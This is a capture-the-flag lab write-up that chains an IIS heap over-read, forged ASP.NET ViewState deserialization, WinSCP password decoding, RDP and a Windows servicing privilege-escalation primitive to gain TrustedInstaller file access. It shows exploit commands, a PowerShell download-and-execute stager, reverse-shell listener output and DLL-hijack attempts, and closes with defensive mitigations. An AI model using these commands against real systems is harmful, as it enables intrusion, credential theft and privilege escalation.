# DarkTrust

## Executive Summary

This engagement targeted `10.129.85.168` (`DARKTRUST`), a standalone Windows Server 2025 Datacenter host (build 26100) running IIS 10.0 and ASP.NET with no starting credentials and only two exposed services. The scope was the user and root flags. Because the host is not domain-joined, there was no directory to enumerate and the entire chain had to run through the web stack and the interactive logon it eventually exposed.

The public site leaked its own ASP.NET `machineKey` through the HTTP.sys multi-range heap over-read tracked as `CVE-2026-145705` (`iis2bleed`). That key used the legacy `SHA1`/`3DES` algorithms, so I forged a signed `__VIEWSTATE` carrying a `TypeConfuseDelegate` gadget and obtained remote code execution as the IIS application-pool identity `DARKTRUST\svc_web`. From that context I read the local WinSCP configuration, recovered `sarah`'s reversibly-encoded saved password, and logged on over RDP, which supplied the interactive token the next stage required. That stage was the Windows Component-Based Servicing `ICbsSession9` external transformer executor (`CVE-2026-88235`, the TrustFall chain), which handed an unprivileged interactive caller a file primitive that runs inside `TiWorker.exe` as `TrustedInstaller`. The intended `tzres.dll` hijack did not fire on build 26100, so I tunnelled the tool's caller-side stat check through a directory junction and used the same primitive to read `C:\Users\Administrator\Desktop\root.txt` directly. Both flag values are redacted as `<USER_FLAG_REDACTED>` and `<ROOT_FLAG_REDACTED>`.

## Background

DarkTrust is a single standalone Windows Server 2025 Datacenter host, build 26100, with no Active Directory and a workgroup of the same name. IIS 10.0 serves an ASP.NET application on `443/tcp` behind a self-signed `CN=DarkTrust` certificate; RDP is the only other reachable service on `3389/tcp`. There is no directory, share, mail server, or database to pivot through, so the theme of the box is trust placed in the wrong places: the web application hands out the key material it uses to authenticate its own state, a desktop application stores a session password with a reversible transform, and a privileged servicing component executes a caller-supplied file operation for anyone holding an interactive token.

The chain is short and each hop depends on the previous one. The heap over-read gives key material; the key material gives code execution in the web application; the web application's configuration gives an interactive account; the interactive token unlocks the servicing primitive; and the servicing primitive reads the protected flag.

```mermaid
flowchart TD
    A["HTTPS 443<br/>IIS 10.0 / ASP.NET<br/>DarkTrust Advisory"] --> B["iis2bleed CVE-2026-145705<br/>HTTP/2 multi-range heap over-read"]
    B --> C["ASP.NET machineKey<br/>SHA1 / 3DES"]
    C --> D["Forged __VIEWSTATE<br/>TypeConfuseDelegate gadget"]
    D --> E["RCE as DARKTRUST svc_web"]
    E --> F["WinSCP.ini saved session<br/>sarah password recovered"]
    F --> G["RDP as sarah<br/>interactive token"]
    G --> H["TrustFall CVE-2026-88235<br/>DAEDALUS-CBS"]
    H --> I["TiWorker.exe as TrustedInstaller<br/>CBS external transformer executor"]
    I --> J["Directory junction + copy primitive<br/>read root.txt"]
```

## Contents

1. Reconnaissance
2. Leaking the ASP.NET `machineKey` (iis2bleed, `CVE-2026-145705`)
3. Forging `__VIEWSTATE` for code execution
4. WinSCP saved session and `sarah`
5. RDP and the interactive token
6. TrustFall: the CBS external transformer executor (`CVE-2026-88235`)
7. The `tzres.dll` trigger that never fired
8. Reading `root.txt` with the copy primitive
9. Tooling and evidence
10. Defensive Takeaways

## 1. Reconnaissance

A full TCP sweep came back almost entirely filtered, which immediately framed the problem: the web stack had to provide both the foothold and the escalation context.

```bash
nmap --privileged -Pn -p- -T4 -oA recon/nmap_all $IP
```

```
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
443/tcp  open  https
3389/tcp open  ms-wbt-server
```

I ran a service and certificate scan against the two open ports.

```bash
nmap -Pn -sV -sC -p 443,3389 -oN recon/nmap_services.nmap $IP
```

```
443/tcp  open  ssl/https?
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Issuer: commonName=DarkTrust
| Public Key type: rsa / 2048 bits
| Signature Algorithm: sha256WithRSAEncryption
|_SHA-256: 8b3d 25a0 f004 e6f3 b8c0 4d85 cdc5 755c 2a46 4327 179f ec90 4070 43ab f2c5 de8e
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The certificate names the host `DarkTrust` and is self-signed, so there was no internal PKI to read. Two facts shaped everything that followed. First, the site is ASP.NET and its server header is `Microsoft-IIS/10.0`, which means the requests to pay attention to are the ones the application framework authenticates rather than the ones it merely parses. Second, only IIS and RDP are reachable, so the interactive logon on `3389/tcp` is going to matter as soon as I have a credential for it.

I set the two variables used for the rest of the run. The host is standalone and nothing needed name resolution, so only the addresses went into the environment.

```bash
export IP=10.129.85.168
export LHOST=10.10.17.155   # tun0
```

The landing page is a small marketing site, titled _DarkTrust Advisory_, served as a static `index.html` alongside the ASP.NET application.

![Full-port nmap output showing only 443 and 3389 open, plus the DarkTrust service scan](../.gitbook/assets/01_recon.png)

_Kali: only IIS over TLS and RDP are reachable, and the certificate names the host DarkTrust._

## 2. Leaking the ASP.NET `machineKey` (iis2bleed, `CVE-2026-145705`)

ASP.NET signs and encrypts the `__VIEWSTATE` field it round-trips to the browser, and it does so with a `machineKey` that normally lives in `web.config` or the machine-level configuration. `CVE-2026-145705` is an off-by-one in HTTP.sys multi-range response handling that copies one byte beyond the final requested range, so a request for more ranges than the server clamps will return a trailing part that overlaps adjacent heap memory. If that memory happens to hold an in-process copy of the configuration, the key material comes back in the response body. The iis2bleed PoC packages the fingerprint, the range-capable target discovery, and the key extraction.

I started with the fingerprint stage, which only decides whether the target is worth a leak attempt.

```bash
python3 iis2bleed_leak.py --detect https://$IP
```

```
[*] Fingerprinting https://10.129.85.168/ ...
[+] HTTP 200 | Server: Microsoft-IIS/10.0 | X-Powered-By: ASP.NET | Accept-Ranges: <none>
[+] Negotiated protocol: h2
[*] Discovering a static, range-capable target ...
[+] Range-capable static target FOUND: https://10.129.85.168/index.html (Accept-Ranges: bytes, Content-Range: bytes 0-15/10456)
[!] /index.html: 17 parts for a 17-range request -> LIKELY VULNERABLE
[+] Verdict: LIKELY VULNERABLE
```

The site advertises HTTP/2 (`h2`) over ALPN, `X-Powered-By: ASP.NET`, and a static `index.html` that honours byte ranges. A first pass with the generic leak mode pulled 800 bytes of out-of-bounds heap back but found no structured secrets in it, which is a common outcome because the relevant configuration page has to be resident in the process at the moment of the request.

The targeted mode does two things: it primes the scenario by making the server cache a configuration-shaped response, then it issues the over-large multi-range request while the key page is resident.

```bash
python3 iis2bleed_leak.py --path /index.html check https://$IP   # -> loot/phase1_gody_check.txt
python3 iis2bleed_leak.py --path /index.html leak  https://$IP   # -> loot/phase1_gody_leak.txt
```

```
[+] Vehicle: /index.html (10456 bytes, SHA256 c93d12cbbed0a128…)
[*] Cache placement request /WEB~1.CON: [404, 404]
[*] Offset 10200: HTTP/2 stream reset: 8
[*] Offset 9944:  HTTP/2 stream reset: 8
[*] Offset 9432:  HTTP/2 stream reset: 8
[+] Exact stale range at offset 8408; 8408 out-of-bounds bytes
[+] Explicit machineKey recovered from the out-of-bounds tail
[*] Validation algorithm: SHA1
```

The recovered keys (`loot/machinekey.txt`) carry the legacy algorithms that make forgery practical: `validation=SHA1` and `decryption=3DES`. The key values are the crown jewels of the box and are redacted here; the working copies stayed in `loot/`.

```
validationkey=<redacted>
decryptionkey=<redacted>
validation=SHA1
decryption=3DES
```

![iis2bleed check and leak output recovering the ASP.NET machineKey with the validation and decryption key values redacted](../.gitbook/assets/02_machinekey_leak.png)

_Kali: the HTTP/2 multi-range over-read returns the process-resident machineKey; the key values are redacted here._

> **Warning:** An earlier attempt with an unrelated "IIS2Bleed" toolkit returned a plausible-looking but bogus key and a false "vulnerable" verdict. The confirmable leak only came from the PoC whose `check` stage first proves the stale range at a concrete offset, so I treat any key as unverified until a forged token is accepted by the server. That server-side acceptance check is the real proof, not the tool's own optimism.

## 3. Forging `__VIEWSTATE` for code execution

With a `machineKey` in hand, the `__VIEWSTATE` field stops being application state and becomes attacker-controlled input that the framework will deserialize after it verifies the MAC. The classic gadget for the .NET `BinaryFormatter` path is `TypeConfuseDelegate`, which smuggles a `Process.Start` call inside an object graph the serializer is willing to instantiate. The forger wraps that graph in a legacy `ObjectStateFormatter` stream (token `0x32`), signs it with `HMAC-SHA1(validationKey, payload || generator)`, and base64-encodes the result.

I kept a pristine template at `loot/legacy_template.bin` with a fixed-length command marker so the variable-length command can be spliced in without disturbing the surrounding .NET type records. A first attempt with Mono-produced payloads did not execute on the target at all; the native .NET legacy template was the one that worked.

```bash
python3 viewstate_gen.py --template loot/legacy_template.bin \
  --keyfile loot/machinekey.txt --generator CA0B0334 \
  --cmd "whoami" --post https://$IP/Default.aspx
```

```
[+] command length=6 payload=4101 bytes signed=5496 chars alg=SHA1
[+] self-check MAC match: True
[+] POST https://10.129.85.168/Default.aspx -> HTTP 500 (3490 bytes, Microsoft-IIS/10.0)
```

A `500` here is the expected success signal, not a failure. The gadget runs `cmd.exe /c <command>` during deserialization, and the page render then throws because the ViewState stream is not a real gridded page state; the server returns the generic _Runtime Error_ page with the deserialization detail suppressed because `customErrors` is on.

To confirm execution from outside the process, I pointed the payload at reachable URLs on my own HTTP server and watched the access log. The requests arrived from the target, which proves server-side execution independently of anything the page rendered.

```bash
python3 -m http.server 8000
```

```
10.129.85.168 - - "GET /curl_probe HTTP/1.1" 404 -
10.129.85.168 - - "GET /native_probe HTTP/1.1" 404 -
```

The `404` is only because those probe filenames do not exist; the durable evidence is that the target made the requests at all. With execution confirmed, I served a small PowerShell stager over the same HTTP server and pointed the ViewState at it.

```powershell
iwr http://10.10.17.155:8000/stager.ps1 | iex
```

```
# nc -lvnp 4444
listening on [any] 4444 ...
10.129.85.168: inverse host lookup failed: Unknown host
connect to [10.10.17.155] from (UNKNOWN) [10.129.85.168] 61874
[stager] connected as WORKGROUP\DARKTRUST$ on DARKTRUST
whoami
darktrust\svc_web
PS C:\Windows\System32\inetsrv> hostname; whoami; type C:\Users\svc_web\Desktop\user.txt
DarkTrust
darktrust\svc_web
<USER_FLAG_REDACTED>
```

The shell runs as the application-pool identity `DARKTRUST\svc_web` from `C:\Windows\System32\inetsrv`. That identity is enough to read the user flag at `C:\Users\svc_web\Desktop\user.txt`.

![viewstate\_gen signing and posting the forged ViewState, target-side probe callbacks, and the resulting svc\_web shell reading user.txt with the flag redacted](../.gitbook/assets/03_viewstate_rce.png)

_Kali: the forged ViewState is accepted (HTTP 500), the probes callback, and the stager lands as svc\_web; the user flag is redacted._

**user.txt** (`C:\Users\svc_web\Desktop\user.txt`): `<USER_FLAG_REDACTED>`

## 4. WinSCP saved session and `sarah`

As `svc_web` I enumerated the installed applications. A WinSCP installation left its configuration in the default location, and a saved session is a good place to look for a stronger credential because FTP clients often persist passwords for convenience.

```powershell
type "C:\Program Files\WinSCP\WinSCP.ini"
```

```
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=<redacted>
```

WinSCP's non-master-password storage is not a hash; it is a byte transform keyed by `UserName` and `HostName`. Each stored byte is hex-encoded and recovered with `plain = (~(cipher ^ 0xA3)) & 0xFF`, after which the version header, padding, and the `UserName+HostName` prefix are stripped. Because the session is keyed by its own host and user fields, the decoder needs both, which is why pulling the whole `[Sessions\sarah@...]` block matters rather than just the `Password` line.

The decoder accepts the section directly from the INI file.

```bash
python3 winscp_decrypt.py --ini WinSCP.ini \
  --section 'Sessions\sarah@dc.darktrust.htb'
```

```
sarah
<SARAH_PASSWORD_REDACTED>
```

The recovered password is stored in `loot/sarah_password.txt` and is redacted here. It is a working logon for the interactive session on `3389/tcp`.

![WinSCP.ini saved session for sarah and the winscp\_decrypt.py output with the password redacted](../.gitbook/assets/04_winscp_ini.png)

_Kali: WinSCP stores sarah's session password with a reversible transform, so the saved session decodes back to plaintext._

## 5. RDP and the interactive token

RDP was the next step, and it needed a small detour. FreeRDP defaults to negotiating NLA (CredSSP) and consults the local Kerberos configuration while doing so. My Kali `/etc/krb5.conf` still pointed at an unrelated lab realm, so the connection failed with KDC errors that had nothing to do with the target.

```
[ERROR][com.winpr.sspi.Kerberos] - [krb5glue_get_init_creds]: krb5_init_creds_get (Cannot contact any KDC for realm 'MILLENNIUM.CORP' [-1765328228])
```

I fixed it by giving FreeRDP a Kerberos configuration with no default realm and forcing TLS-only security instead of NLA, which sidesteps the Kerberos exchange entirely.

```bash
printf '[libdefaults]\n    dns_lookup_realm = false\n' > /tmp/krb5-empty.conf
KRB5_CONFIG=/tmp/krb5-empty.conf xfreerdp3 /v:$IP /u:sarah /p:'<SARAH_PASSWORD_REDACTED>' \
  /cert:ignore /sec:tls /size:1024x768 \
  /shell:'C:\Users\Public\rdp_shell.cmd'
```

Rather than drive a graphical desktop, I used RDP's alternate-shell option to launch a small stager (`share/http/rdp_shell.cmd`) as the session's shell. It pulls a PowerShell stager that connects back to a listener on the operator host.

```
[20:35:06] connection from ('10.129.85.168', 50839)
[stager] connected as DARKTRUST\sarah on DARKTRUST
```

The value of this session is not the command shell; it is the logon type. An RDP logon is an interactive logon, and the Windows servicing component abused in the next section gates its privileged operation on exactly that. The tool's own preflight confirms the caller holds an interactive token, so the RDP hop is a prerequisite rather than a convenience.

![FreeRDP command with the Kerberos KDC errors for MILLENNIUM.CORP and the alternate-shell stager landing as DARKTRUST sarah](../.gitbook/assets/05_rdp_sarah.png)

_Kali: forcing TLS-only security past the stale Kerberos realm, then the alternate-shell stager returning an interactive sarah session._

The alternate shell confirms the session from the operator side, but it is worth seeing the desktop itself. Inside the session, the server configuration tool names the machine `DARKTRUST` in the `WORKGROUP` workgroup and shows the remote desktop service enabled, which matches the standalone host the certificate scan suggested.

![Server configuration tool showing the DARKTRUST computer name, the WORKGROUP workgroup, and Remote desktop enabled](../.gitbook/assets/10_rdp_workgroup.png)

_RDP session: the host is standalone in a `WORKGROUP`, with the remote desktop service enabled._

Behind that session the alternate shell lands on a normal command prompt as `sarah`, which is the interactive logon the servicing primitive in the next section requires.

![Command prompt inside the RDP session showing the PS C:\Users\sarah> prompt](../.gitbook/assets/09_rdp_sarah_prompt.png)

_RDP session: the alternate shell drops to a `C:\Users\sarah` command prompt inside the interactive desktop._

## 6. TrustFall: the CBS external transformer executor (`CVE-2026-88235`)

Windows Component-Based Servicing (CBS) runs its work through `TiWorker.exe`, which runs as `TrustedInstaller` and, by design, owns enough privilege to replace operating-system files. `CVE-2026-88235` is the observation that the CBS `ICbsSession9` interface exposes an _external transformer executor_ to a caller that merely holds an interactive token. The caller does not need administrative rights. The executor then performs file operations with `TiWorker.exe`'s identity, so an unprivileged interactive user can ask `TrustedInstaller` to read, move, or copy files the user cannot touch. The DAEDALUS-CBS proof of concept (`cbs_runner.exe`) drives that interface.

The first command is a non-destructive capability check. `check` only confirms that the caller holds an interactive token and that `ICbsSession9` activation and the executor creation succeed.

```powershell
.\cbs_runner.exe check
```

```
CVE-2026-88235 | TRUSTEDINSTALLER PRIMITIVE
  INTERACTIVE token:                         yes
  CoCreateInstance(ICbsSession9)               0x00000000
  ICbsSession9::Initialize                     0x00000000
  CreateExternalTransformerExecutor            0x00000000
  [VULNERABLE] Low-privilege INTERACTIVE caller obtained the privileged executor.
```

All four HRESULTs are `S_OK` (`0x00000000`), and the tool reports the primitive available. The next stage is to translate a file primitive into code execution by placing a payload where a privileged process will load it.

![cbs\_runner.exe check reporting an interactive token, successful ICbsSession9 activation, and the privileged executor as vulnerable](../.gitbook/assets/06_trustfall_check.png)

_RDP session: the CBS executor preflight confirms an interactive caller reaches the TrustedInstaller-context executor._

## 7. The `tzres.dll` trigger that never fired

The intended escalation places a payload DLL at a path that a privileged service loads from. The classic CBS-adjacent target is the WMI time-zone resource DLL, `tzres.dll`, which `WmiPrvSE.exe` loads when something calls into the WMI time-zone provider (for example, `systeminfo`). I built an x64 payload DLL (`tzres_v2.dll`, SHA-256 `139FF9805569A6AB33CB558C31A26E05720DAC6B9BBEE0E1D498A9097DED92C5`) that writes a marker file and then connects back to a listener. Everything after this point is a documented dead end, kept because it is the difference between the intended path and the one that actually completed.

The first attempt copied the payload into the `wbem` directory, which is the historical hijack location.

```powershell
.\cbs_runner.exe copy --src C:\Users\Public\tzres_v2.dll --dst C:\Windows\System32\wbem\tzres.dll
```

```
[*] COPY DATA SUCCESS
target-exists: yes
```

The copy itself is significant: an unprivileged interactive user just wrote a binary into a protected system directory as `TrustedInstaller`, and the tool verified the target hash. But the trigger did not fire. Starting `systeminfo` did not load the staged DLL; a freshly created `WmiPrvSE.exe` never mapped `tzres.dll`, no marker file appeared, and no callback landed. This build does not resolve the WMI time-zone resource from the `wbem` directory.

I tried the sibling location, replacing the real resource DLL in `System32`. The move and copy both succeeded and the hash on the target matched the payload exactly.

```powershell
.\cbs_runner.exe move --src C:\Windows\System32\tzres.dll --dst C:\Windows\System32\tzres_orig.dll
.\cbs_runner.exe copy --src C:\Users\Public\tzres_v2.dll --dst C:\Windows\System32\tzres.dll
Get-FileHash C:\Windows\System32\tzres.dll -Algorithm SHA256
```

```
[*] MOVE DATA SUCCESS
[*] COPY DATA SUCCESS
Hash : 139FF9805569A6AB33CB558C31A26E05720DAC6B9BBEE0E1D498A9097DED92C5
```

Running `systeminfo` from both the `sarah` and `svc_web` shells, including after killing the cached `WmiPrvSE` processes, still produced no `NETWORK SERVICE` callback and no marker entry. To separate "the trigger is dead" from "the payload is broken", I loaded the DLL directly through `LoadLibrary` from the `sarah` shell; the callback executed there and then, which proves the DLL is good and it is the load path that never happens. `SigmaPotato` was staged as the fallback `SeImpersonatePrivilege` step but was never reached, because the primitive that did work made it unnecessary.

> **Important:** Two facts have to hold to call a DLL hijack dead on a specific build: the file must be written with the intended contents (verified by hash), and the load must be attempted in a context that would reveal success. Here the hash matched and the load was attempted repeatedly, including against a cold `WmiPrvSE`, so the conclusion is about the load path and not about the copy.

## 8. Reading `root.txt` with the copy primitive

The executor worked perfectly even though the DLL-load target was dead, so I used the same primitive for what it is: an arbitrary `TrustedInstaller`-context file operation. Reading the Administrator profile directly runs into a guard in the tool, not in Windows. `cbs_runner.exe` stats the source as the caller before it asks `TiWorker.exe` to do anything, and `sarah` cannot stat anything under `C:\Users\Administrator`, so the tool aborts with `source does not exist`.

A directory junction bypasses that guard without any privilege, because creating a junction is an ordinary operation. I pointed a junction in a readable location at the protected directory, so the caller-side stat succeeds against the junction path while `TiWorker.exe` follows the reparse point as `TrustedInstaller` and reads the real contents.

```powershell
cmd /c "mklink /J C:\Users\Public\admd C:\Users\Administrator\Desktop"
.\cbs_runner.exe copy --src C:\Users\Public\admd --dst C:\Users\Public\AdmDesktop --type Directory
```

```
  type:        Directory
  CoInitializeEx                               0x00000000
  CoCreateInstance(ICbsSession9)               0x00000000
  CreateExternalTransformerExecutor            0x00000000
  Executor::Install                            0x00000000
  Executor::Commit                             0x00000000
[*] COPY DATA SUCCESS
target-exists: yes
```

The privileged copy staged the Administrator desktop in a readable location.

```powershell
Get-ChildItem C:\Users\Public\AdmDesktop -Recurse
Get-Content C:\Users\Public\AdmDesktop\root.txt
```

```
C:\Users\Public\AdmDesktop\desktop.ini    282
C:\Users\Public\AdmDesktop\root.txt        34
<ROOT_FLAG_REDACTED>
```

The negative space is the lesson: the head of this chain will always be the file primitive, and any place the primitive writes should be considered reachable regardless of which specific load trigger the operator came looking for.

![Directory junction to the Administrator desktop, the TrustFall directory copy succeeding with all stages returning success, and root.txt read with the flag redacted](../.gitbook/assets/07_junction_root.png)

_RDP session: the junction makes the caller-side stat pass, and the TrustedInstaller-context copy returns root.txt; the flag is redacted._

**root.txt** (`C:\Users\Administrator\Desktop\root.txt`, read as `TrustedInstaller`): `<ROOT_FLAG_REDACTED>`

## 9. Tooling and evidence

| Artifact                                                     | Purpose                                                                                                              |
| ------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------- |
| `iis2bleed_leak.py`                                          | HTTP.sys multi-range heap over-read (`CVE-2026-145705`); evidence in `loot/phase1_gody_*.txt`, `loot/machinekey.txt` |
| `viewstate_gen.py` + `loot/legacy_template.bin`              | Legacy `ObjectStateFormatter` forger (`HMAC-SHA1` + `TypeConfuseDelegate`)                                           |
| `winscp_decrypt.py`                                          | WinSCP reversible saved-password decoder (`loot/sarah_password.txt`)                                                 |
| `share/http/stager.ps1`, `sarah_stager.ps1`, `rdp_shell.cmd` | Alternate-shell and ViewState stagers (ports 4445/4446)                                                              |
| `share/http/cbs_runner.exe`                                  | DAEDALUS-CBS proof of concept (`CVE-2026-88235`)                                                                     |
| `share/http/tzres_v2.dll`                                    | x64 callback payload, SHA-256 `139FF980…D92C5` (staged, load trigger dead)                                           |
| `share/http/sigma_potato.exe`                                | SigmaPotato fallback, staged but not reached                                                                         |
| `loot/phase5_trustfall.txt`                                  | TrustFall stage evidence and the junction deviation note                                                             |

## 10. Defensive Takeaways

| Weakness                                                                                                                                                           | Mitigation                                                                                                                                                                                                                     |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| HTTP.sys multi-range response handling over-reads one byte past the last requested range (`CVE-2026-145705`), leaking process-resident configuration               | Apply the HTTP.sys fix, restrict or normalise multi-range requests at the WAF, and treat any response that returns more parts than requested as a compromise indicator                                                         |
| The ASP.NET application uses a legacy `machineKey` with `SHA1` validation and `3DES` decryption, and the key is reachable in process memory                        | Set an explicit modern `machineKey` (AES/SHA256), rotate it on any suspected exposure, and keep long-lived secrets out of request-serving process memory where the framework allows it                                         |
| Forged `__VIEWSTATE` is deserialized after MAC validation, so leaked key material becomes code execution                                                           | Enforce ViewState MAC, disable ViewState where it is unused, block unsafe `BinaryFormatter` deserialization at the application or runtime level, and alert on `500`s from `Default.aspx` with oversized `__VIEWSTATE` payloads |
| The web application runs as an application-pool identity with write access to `C:\Program Files\WinSCP`, exposing a reversibly-encoded saved password              | Run the application pool as a least-privilege identity, remove write access to application directories, and never store session passwords with reversible obfuscation; use a master password or key-based authentication       |
| RDP is exposed with no network restriction, and a single recovered credential yields an interactive logon that unlocks the CBS primitive                           | Require NLA, enforce MFA, restrict `3389/tcp` to management networks, and monitor for interactive logons from unexpected hosts and accounts                                                                                    |
| The CBS `ICbsSession9` external transformer executor grants any caller holding an interactive token a `TrustedInstaller`-context file primitive (`CVE-2026-88235`) | Apply the servicing fix, monitor `TiWorker.exe` file operations issued outside a servicing window, and treat non-administrative interactive callers invoking the executor as a high-severity alert                             |
| The copy primitive writes attacker files into protected directories such as `System32` and `System32\wbem` under a trusted identity                                | Audit writes into protected system paths by signing and integrity-aware identities, enable file-integrity monitoring on `System32`, and alert on new binaries whose signer is not Microsoft                                    |
| A directory junction lets a low-privileged user redirect a privileged file operation past a caller-side check                                                      | Monitor reparse-point creation in user-writable directories, and treat privileged services that follow user-created junctions as a design hazard                                                                               |

***

_Syntropy Security Field Manual_
